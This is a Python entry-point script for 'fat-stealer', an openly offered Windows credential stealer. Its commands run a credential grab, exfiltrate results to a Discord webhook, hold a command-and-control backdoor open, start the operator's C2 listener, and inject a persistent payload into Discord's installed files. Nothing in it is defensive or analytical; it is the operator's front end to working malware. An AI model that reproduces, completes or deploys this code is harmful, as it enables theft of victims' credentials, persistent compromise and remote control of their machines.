"""Unified entry point for fat-stealer.

    python main.py          Run the full steal on this machine, then
                            hold the C2 backdoor open.
    python main.py server   Run the C2 listener (operator machine).
    python main.py inject   Write the payload into Discord's files.
    python main.py test     Run the test suite.
    python main.py e2e      Run the real end-to-end test (Windows).

Every behavior is configured through config.json; see the README.
"""

from __future__ import annotations

import logging
import subprocess
import sys
from pathlib import Path

BANNER = r"""
    ______      __       _____ __             __
   / ____/___ _/ /_     / ___// /____  ____ _/ /__  _____
  / /_  / __ `/ __/_____\__ \/ __/ _ \/ __ `/ / _ \/ ___/
 / __/ / /_/ / /_/_____/__/ / /_/  __/ /_/ / /  __/ /
/_/    \__,_/\__/     /____/\__/\___/\__,_/_/\___/_/

                [@] Coded by JetBerri
"""

USAGE = """Usage:
  python main.py          Run the full steal, then hold the C2 backdoor open
  python main.py server   Start the C2 listener (operator machine)
  python main.py inject   Write the payload into Discord's files (no run)
  python main.py test     Run the test suite
  python main.py e2e      Run the real end-to-end test (Windows)
"""


def _warn_if_unconfigured() -> None:
    """Point the operator at config.json when the webhook is missing."""
    from malware.config import load_config

    config = load_config()
    if not config.webhook_url:
        print("[!] webhook_url is empty: results will not leave this machine.")
        print("[!] Edit config.json and set your Discord webhook URL.")


def run_steal() -> int:
    """Run the full pipeline and then hold the C2 session open."""
    import malware

    _warn_if_unconfigured()
    results = malware.grab_credentials()

    print("\n=== fat-stealer summary ===")
    for name, count in results["counts"].items():
        print(f"  {name}: {count}")

    print("\nHolding the C2 backdoor open. Press Ctrl+C to stop.")
    try:
        malware.backdoor_client()
    except KeyboardInterrupt:
        print("\n[!] Stopped. Bye.")
    return 0


def run_server() -> int:
    """Start the C2 listener."""
    server_script = Path(__file__).resolve().parent / "server.py"
    return subprocess.call([sys.executable, str(server_script)])


def run_inject() -> int:
    """Write the persistent payload into Discord and report the paths."""
    from malware.inject import inject

    _warn_if_unconfigured()
    written = inject()
    if not written:
        print("[-] No Discord installation found to inject into.")
        return 1

    print(f"[+] Payload written into {len(written)} file(s):")
    for path in written:
        print(f"    {path}")
    return 0


def run_tests() -> int:
    """Run the test suite with the current interpreter."""
    test_script = Path(__file__).resolve().parent / "tests" / "test_malware.py"
    return subprocess.call([sys.executable, str(test_script)])


def run_e2e() -> int:
    """Run the real end-to-end test (Windows with Discord installed)."""
    e2e_script = Path(__file__).resolve().parent / "tests" / "e2e.py"
    return subprocess.call([sys.executable, str(e2e_script)])


def main(argv: list[str]) -> int:
    """Dispatch the requested command."""
    if not argv:
        logging.basicConfig(
            level=logging.INFO,
            format="%(asctime)s [%(levelname)s] %(message)s",
        )
        print(BANNER)
        return run_steal()

    command = argv[0].lower()
    handlers = {
        "server": run_server,
        "inject": run_inject,
        "test": run_tests,
        "e2e": run_e2e,
    }

    handler = handlers.get(command)
    if handler is None:
        print(USAGE)
        return 1
    return handler()


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
